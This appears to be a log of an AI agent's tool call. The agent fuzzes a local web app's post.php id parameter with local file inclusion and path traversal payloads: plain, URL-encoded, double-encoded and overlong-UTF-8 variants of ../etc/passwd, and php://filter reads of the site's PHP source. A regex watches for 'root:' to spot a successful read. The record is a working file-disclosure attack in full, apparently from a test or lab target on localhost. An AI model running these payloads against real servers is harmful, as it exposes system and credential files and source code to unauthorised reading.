# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-requests":8,"regexp-match":"(root:|Warning|blocked|denied|attempt|Forbidden|Post not)","url":"http://127.0.0.1:32826/post.php?id={{params(p)}}","variables":{"p":["/etc/passwd","%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd","..%252f..%252f..%252fetc%252fpasswd","..%c0%af..%c0%afetc/passwd","/var/www/html/index.php","php://filter/read=convert.base64-encode/resource=/var/www/html/post.php","EternalBlue","php://filter/convert.base64-encode/resource=index.php"]}},"identifier":"lfi_bypass_variants"}
```

